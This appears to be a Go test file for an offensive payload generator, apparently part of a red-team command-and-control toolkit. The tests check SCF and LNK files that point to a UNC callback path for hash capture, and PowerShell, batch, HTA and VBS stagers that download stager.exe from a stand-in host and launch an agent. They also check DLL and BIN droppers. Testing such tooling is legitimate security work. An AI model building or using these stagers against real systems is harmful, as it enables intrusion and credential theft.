package payload

import (
	"bytes"
	"encoding/base64"
	"os"
	"path/filepath"
	"testing"
)

func TestSCF(t *testing.T) {
	cfg := Config{Type: TypeSCF, Callback: "10.10.10.1"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("SCF generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, `[Shell]`) {
		t.Error("SCF missing [Shell] header")
	}
	if !contains(s, `IconFile=\\10.10.10.1\share\icon.ico`) {
		t.Error("SCF missing IconFile UNC path")
	}
	if !contains(s, `Command=2`) {
		t.Error("SCF missing Command=2")
	}
}

func TestSCFNoCallback(t *testing.T) {
	cfg := Config{Type: TypeSCF}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("SCF without --callback should fail")
	}
}

func TestPS1Download(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Fingerprint: "AB:CD:EF"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "http://10.0.0.1/stager.exe") {
		t.Errorf("PS1 missing download URL, got: %s", s)
	}
	if !contains(s, "10.0.0.1:11601 -fp AB:CD:EF") {
		t.Errorf("PS1 missing agent args, got: %s", s)
	}
}

func TestPS1CustomDownload(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Download: "http://10.0.0.1:8080/stager.exe"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "http://10.0.0.1:8080/stager.exe") {
		t.Errorf("PS1 missing custom download URL, got: %s", s)
	}
}

func TestPS1Embedded(t *testing.T) {
	tmpFile := filepath.Join(t.TempDir(), "stager.bin")
	if err := os.WriteFile(tmpFile, []byte("FAKESTAGER"), 0644); err != nil {
		t.Fatal(err)
	}
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Embed: tmpFile}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 embedded generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "FromBase64String") {
		t.Errorf("PS1 embedded missing base64 decode, got: %s", s)
	}
	if !contains(s, "10.0.0.1:11601") {
		t.Errorf("PS1 embedded missing server address, got: %s", s)
	}
}

func TestBATDownload(t *testing.T) {
	cfg := Config{Type: TypeBAT, Server: "10.0.0.1:11601"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("BAT generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "@echo off") {
		t.Errorf("BAT missing @echo off, got: %s", s)
	}
	if !contains(s, "http://10.0.0.1/stager.exe") {
		t.Errorf("BAT missing download URL, got: %s", s)
	}
}

func TestHTADownload(t *testing.T) {
	cfg := Config{Type: TypeHTA, Server: "10.0.0.1:11601"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("HTA generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "Window_OnLoad") {
		t.Errorf("HTA missing Window_OnLoad, got: %s", s)
	}
	if !contains(s, "http://10.0.0.1/stager.exe") {
		t.Errorf("HTA missing download URL, got: %s", s)
	}
}

func TestVBSDownload(t *testing.T) {
	cfg := Config{Type: TypeVBS, Server: "10.0.0.1:11601"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("VBS generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "MSXML2.XMLHTTP") {
		t.Errorf("VBS missing MSXML2.XMLHTTP, got: %s", s)
	}
	if !contains(s, "http://10.0.0.1/stager.exe") {
		t.Errorf("VBS missing download URL, got: %s", s)
	}
}

func TestLNKCapture(t *testing.T) {
	cfg := Config{Type: TypeLNK, Callback: "10.10.10.1"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("LNK capture generation failed: %v", err)
	}
	if len(data) == 0 {
		t.Error("LNK capture generated empty data")
	}
}

func TestLNKExecute(t *testing.T) {
	cfg := Config{Type: TypeLNK, Server: "10.0.0.1:11601", Callback: "10.10.10.1"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("LNK execute generation failed: %v", err)
	}
	if len(data) == 0 {
		t.Error("LNK execute generated empty data")
	}
}

func TestDLLDownload(t *testing.T) {
	cfg := Config{Type: TypeDLL, Server: "10.0.0.1:11601"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("DLL download generation failed: %v", err)
	}
	if len(data) < 1024 {
		t.Errorf("DLL too small: %d bytes (expected at least 1024)", len(data))
	}
	if data[0] != 'M' || data[1] != 'Z' {
		t.Error("DLL missing MZ header")
	}
}

func TestDLLEmbed(t *testing.T) {
	tmpFile := filepath.Join(t.TempDir(), "stager.bin")
	if err := os.WriteFile(tmpFile, []byte("FAKESTAGER"), 0644); err != nil {
		t.Fatal(err)
	}
	cfg := Config{Type: TypeDLL, Embed: tmpFile}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("DLL embed generation failed: %v", err)
	}
	if data[0] != 'M' || data[1] != 'Z' {
		t.Error("DLL embed missing MZ header")
	}
}

func TestDLLNoServerNoEmbed(t *testing.T) {
	cfg := Config{Type: TypeDLL}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("DLL without --server or --embed should fail")
	}
}

func TestBINNoServerNoEmbed(t *testing.T) {
	cfg := Config{Type: TypeBIN}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("BIN without --server or --embed should fail")
	}
}

func TestBINServer(t *testing.T) {
	cfg := Config{Type: TypeBIN, Server: "10.0.0.1:11601"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("BIN download generation failed: %v", err)
	}
	if len(data) < 1024 {
		t.Errorf("BIN too small: %d bytes (expected at least 1024)", len(data))
	}
	if data[0] != 'M' || data[1] != 'Z' {
		t.Error("BIN download missing MZ header")
	}
	if !bytes.Contains(data, []byte("BRWD")) {
		t.Error("BIN download payload missing BRWD config marker")
	}
	idx := bytes.Index(data, []byte("BRWD"))
	if data[idx+4] != 0x01 {
		t.Errorf("BIN download mode byte = 0x%02x, want 0x01", data[idx+4])
	}
	if !bytes.Contains(data, []byte("10.0.0.1")) {
		t.Error("BIN download payload missing server URL")
	}
}

func TestBINServerCustomURL(t *testing.T) {
	cfg := Config{Type: TypeBIN, Server: "10.0.0.1:11601", Download: "http://10.0.0.1:8080/stager.exe"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("BIN download custom URL generation failed: %v", err)
	}
	if !bytes.Contains(data, []byte("http://10.0.0.1:8080/stager.exe")) {
		t.Error("BIN download payload missing custom download URL")
	}
}

func TestBINEmbedded(t *testing.T) {
	tmpFile := filepath.Join(t.TempDir(), "stager.bin")
	stagerData := []byte("FAKE_STAGER_DATA_FOR_TEST")
	if err := os.WriteFile(tmpFile, stagerData, 0644); err != nil {
		t.Fatal(err)
	}
	cfg := Config{Type: TypeBIN, Embed: tmpFile}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("BIN embedded generation failed: %v", err)
	}
	if len(data) == 0 {
		t.Error("BIN embedded payload is empty")
	}
	if !bytes.Contains(data, []byte("BRWD")) {
		t.Error("BIN embedded payload missing BRWD config marker")
	}
	embedded := base64.StdEncoding.EncodeToString(stagerData)
	if !bytes.Contains(data, []byte(embedded)) {
		t.Error("BIN embedded payload missing embedded stager data")
	}
}

func TestNoServerRequired(t *testing.T) {
	types := []PayloadType{TypeHTA, TypeBAT, TypePS1, TypeVBS}
	for _, pt := range types {
		cfg := Config{Type: pt}
		_, err := Generate(cfg)
		if err == nil {
			t.Errorf(" type %s without --server should fail", pt)
		}
	}
}

func TestEmbedAndStager(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Embed: "fake", Stager: "fake"}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("using both --embed and --stager should fail")
	}
}

func TestWSTransport(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Transport: "ws"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 ws transport failed: %v", err)
	}
	s := string(data)
	if !contains(s, "-t ws") {
		t.Errorf("PS1 missing -t ws flag, got: %s", s)
	}
}

func TestNoTLS(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", NoTLS: true}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 noTLS failed: %v", err)
	}
	s := string(data)
	if !contains(s, "-no-tls") {
		t.Errorf("PS1 missing -no-tls, got: %s", s)
	}
}

func contains(s, substr string) bool {
	return len(s) >= len(substr) && (s == substr || len(s) > 0 && containsSubstr(s, substr))
}

func containsSubstr(s, substr string) bool {
	for i := 0; i <= len(s)-len(substr); i++ {
		if s[i:i+len(substr)] == substr {
			return true
		}
	}
	return false
}